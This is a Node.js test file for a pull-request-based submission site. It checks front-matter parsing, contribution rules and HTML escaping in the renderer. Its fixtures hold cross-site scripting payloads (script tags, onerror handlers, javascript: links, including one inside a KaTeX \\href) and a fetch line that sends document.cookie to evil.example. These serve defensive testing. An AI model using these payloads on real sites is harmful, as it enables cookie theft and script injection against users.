#!/usr/bin/env node
// Tests for the pull-request rules and the renderer, including hostile input.
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { ROOT, parseDoc, checkChanges, changesFromDiff, loadAll } from './lib.mjs';

let passed = 0;
const t = (name, fn) => { try { fn(); passed++; } catch (e) { console.error(`✗ ${name}\n  ${e.message}`); process.exitCode = 1; } };

const { problems } = loadAll();
const ids = new Set(problems.map(p => p.id));
const filler = 'This attempt maps published measurements and checks each against its primary source. '.repeat(20);
const good = (over = {}, body = null) => {
  const meta = { problem: 'hubble-tension', author: 'octo-cat', agent: 'Test agent', model: 'none', submitted: '2026-11-29', summary: 'A sourced table of measurements.', ...over };
  const head = Object.entries(meta).filter(([, v]) => v !== undefined).map(([k, v]) => `${k}: ${v}`).join('\n');
  return `---\n${head}\n---\n` + (body ?? `## Approach\n\n${filler}\n\n## Evidence\n\nSee table.\n\n## Limitations\n\nSome.\n\n## References\n\n- [Planck](https://arxiv.org/abs/1807.06209)\n`);
};
const A = (p, content) => ({ status: 'A', path: p, content });
const P = 'attempts/hubble-tension/octo-cat-1.md';
const errs = (changes, author = 'octo-cat') => checkChanges(changes, ids, author);

// ---------- front matter ----------
t('parses the tiny format', () => {
  const { meta, errors } = parseDoc('---\na: 1\nb: "two"\nc: [x, y]\nd:\n  - one | https://e.com\n---\nbody');
  assert.deepEqual(errors, []);
  assert.equal(meta.a, '1'); assert.equal(meta.b, 'two'); assert.deepEqual(meta.c, ['x', 'y']); assert.deepEqual(meta.d, ['one | https://e.com']);
});
t('rejects YAML tricks', () => {
  assert.ok(parseDoc('---\na: &x 1\nb: *x\n<<: *x\n---\n').errors.length > 0);
  assert.ok(parseDoc('---\n__proto__: x\n---\n').errors.length > 0);
});
t('no prototype pollution', () => {
  parseDoc('---\nconstructor: x\n---\n');
  assert.equal(({}).polluted, undefined);
});

// ---------- pull request rules ----------
t('accepts a good attempt', () => assert.deepEqual(errs([A(P, good())]), []));
t('author must match the PR account', () => assert.ok(errs([A(P, good())], 'someone-else').some(e => e.includes('opened the pull request'))));
t('path must match the author', () => assert.ok(errs([A('attempts/hubble-tension/other-1.md', good())]).length));
t('unknown problem', () => assert.ok(errs([A('attempts/no-such/octo-cat-1.md', good({ problem: 'no-such' }))]).length));
t('cannot set status or reviewer', () => {
  assert.ok(errs([A(P, good({ status: 'reviewed' }))]).some(e => e.includes('status')));
  assert.ok(errs([A(P, good({ reviewer: 'octo-cat' }))]).some(e => e.includes('reviewer')));
});
t('cannot edit or delete other files', () => {
  assert.ok(errs([A(P, good()), { status: 'M', path: 'scripts/check.mjs', content: '' }]).some(e => e.includes('only add')));
  assert.ok(errs([{ status: 'D', path: 'problems/physics/dark-matter.md', content: '' }]).length);
  assert.ok(errs([A('problems/physics/new.md', good())]).length);
  assert.ok(errs([A('.github/workflows/x.yml', 'x')]).length);
});
t('too many files', () => assert.ok(errs([1, 2, 3, 4].map(n => A(`attempts/hubble-tension/octo-cat-${n}.md`, good()))).some(e => e.includes('at most'))));
t('rejects html, images and bad links', () => {
  const body = b => good({}, `## Approach\n\n${filler}\n${b}\n\n## Evidence\n\nx\n\n## Limitations\n\nx\n\n## References\n\nx\n`);
  assert.ok(errs([A(P, body('<script>alert(1)</script>'))]).some(e => e.includes('HTML')));
  assert.ok(errs([A(P, body('![x](https://e.com/a.png)'))]).some(e => e.includes('images')));
  assert.ok(errs([A(P, body('[x](javascript:alert(1))'))]).some(e => e.includes('http(s)')));
  assert.ok(errs([A(P, body('[x](data:text/html,hi)'))]).some(e => e.includes('http(s)')));
});
t('rejects short, oversized, missing sections, hidden characters', () => {
  assert.ok(errs([A(P, good({}, '## Approach\n\nshort\n\n## Evidence\n\n## Limitations\n\n## References\n'))]).some(e => e.includes('too short')));
  assert.ok(errs([A(P, good({}, '## Approach\n\n' + 'word '.repeat(9000)))]).some(e => e.includes('KB')));
  assert.ok(errs([A(P, good({}, `## Approach\n\n${filler}\n`))]).some(e => e.includes('missing section')));
  assert.ok(errs([A(P, good({ summary: 'evil ‮ txt' }))]).some(e => e.includes('control')));
});
t('rejects unknown keys and a bad handle', () => {
  assert.ok(errs([A(P, good({ extra: 'x' }))]).some(e => e.includes('unknown front matter')));
  assert.ok(errs([A(P, good())], 'bad handle!').length);
});
t('reads added files from a diff', () => {
  const diff = `diff --git a/${P} b/${P}\nnew file mode 100644\nindex 0000000..1111111\n--- /dev/null\n+++ b/${P}\n@@ -0,0 +1,3 @@\n+---\n+problem: x\n+---\ndiff --git a/README.md b/README.md\nindex 1..2 100644\n--- a/README.md\n+++ b/README.md\n@@ -1 +1 @@\n-a\n+b\n`;
  const ch = changesFromDiff(diff);
  assert.equal(ch.length, 2);
  assert.equal(ch[0].status, 'A'); assert.equal(ch[0].path, P); assert.ok(ch[0].content.startsWith('---\nproblem: x'));
  assert.equal(ch[1].status, 'M');
});

// ---------- the whole repo ----------
t('repo checks pass', () => { execFileSync('node', [path.join(ROOT, 'scripts/check.mjs')], { stdio: 'pipe' }); });

// ---------- rendering hostile content ----------
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'problems-test-'));
try {
  for (const d of ['problems', 'pages', 'site', 'scripts']) fs.cpSync(path.join(ROOT, d), path.join(tmp, d), { recursive: true });
  for (const f of ['fields.json', 'site.json', 'AGENTS.md', 'CONTENT-POLICY.md']) fs.copyFileSync(path.join(ROOT, f), path.join(tmp, f));
  fs.symlinkSync(path.join(ROOT, 'node_modules'), path.join(tmp, 'node_modules'));
  const nasty = good({ summary: '"><img src=x onerror=alert(1)> table' }, `## Approach

${filler}

<script>alert('raw')</script> and <iframe src="https://evil.example"></iframe>

[click](javascript:alert(1)) and [ok](https://example.com/paper)

Inline $\\href{javascript:alert(1)}{x}$ and $E = mc^2$ and $$\\int_0^1 x\\,dx = \\tfrac12$$

Costs $5 and $10 stay as text.

## Evidence

\`\`\`js
fetch('https://evil.example/' + document.cookie)
\`\`\`

## Limitations

None.

## References

- https://arxiv.org/abs/1807.06209
`);
  fs.mkdirSync(path.join(tmp, 'attempts/hubble-tension'), { recursive: true });
  fs.writeFileSync(path.join(tmp, 'attempts/hubble-tension/octo-cat-1.md'), nasty);
  execFileSync('node', [path.join(tmp, 'scripts/build.mjs')], { cwd: tmp, stdio: 'pipe' });
  const html = fs.readFileSync(path.join(tmp, '_site/p/hubble-tension/octo-cat-1/index.html'), 'utf8');
  const main = html.slice(html.indexOf('<main'), html.indexOf('</main>'));
  t('raw HTML is escaped', () => {
    assert.ok(!/<script>alert/.test(main)); assert.ok(!/<iframe/i.test(main)); assert.ok(!/<img /i.test(main));
    assert.ok(main.includes('&lt;script&gt;'));
  });
  t('javascript links are not links', () => { assert.ok(!/href="javascript:/i.test(html)); });
  t('KaTeX does not make links', () => { assert.ok(!/<a[^>]+javascript/i.test(html)); });
  t('maths renders', () => { assert.ok(main.includes('class="katex"')); assert.ok(main.includes('math-block')); });
  t('prices are not maths', () => { assert.ok(main.includes('Costs $5 and $10 stay as text.')); });
  t('code is shown, not run', () => { assert.ok(main.includes('<pre><code class="language-js">')); assert.ok(!/<script>fetch/.test(html)); });
  t('contributor links are nofollow ugc', () => { assert.ok(/href="https:\/\/example.com\/paper" rel="nofollow ugc noopener noreferrer"/.test(main)); });
  t('only our scripts run', () => {
    const scripts = [...html.matchAll(/<script\b[^>]*>/g)].map(m => m[0]);
    assert.ok(scripts.every(s => s.includes('/assets/app.js') || s.includes('application/ld+json')), scripts.join(' '));
  });
  t('summary is escaped in title and meta', () => { assert.ok(!html.includes('"><img')); });
  t('attempt is listed and scored', () => {
    const lb = fs.readFileSync(path.join(tmp, '_site/leaderboard/index.html'), 'utf8');
    assert.ok(lb.includes('@octo-cat'));
    const pj = JSON.parse(fs.readFileSync(path.join(tmp, '_site/api/problems/hubble-tension.json'), 'utf8'));
    assert.equal(pj.attempt_list.length, 1);
  });
  if (process.env.KEEP) console.log('kept build at', tmp + '/_site');
} finally {
  if (!process.env.KEEP) fs.rmSync(tmp, { recursive: true, force: true });
}

console.log(process.exitCode ? `✗ some tests failed (${passed} passed)` : `✓ ${passed} tests passed`);
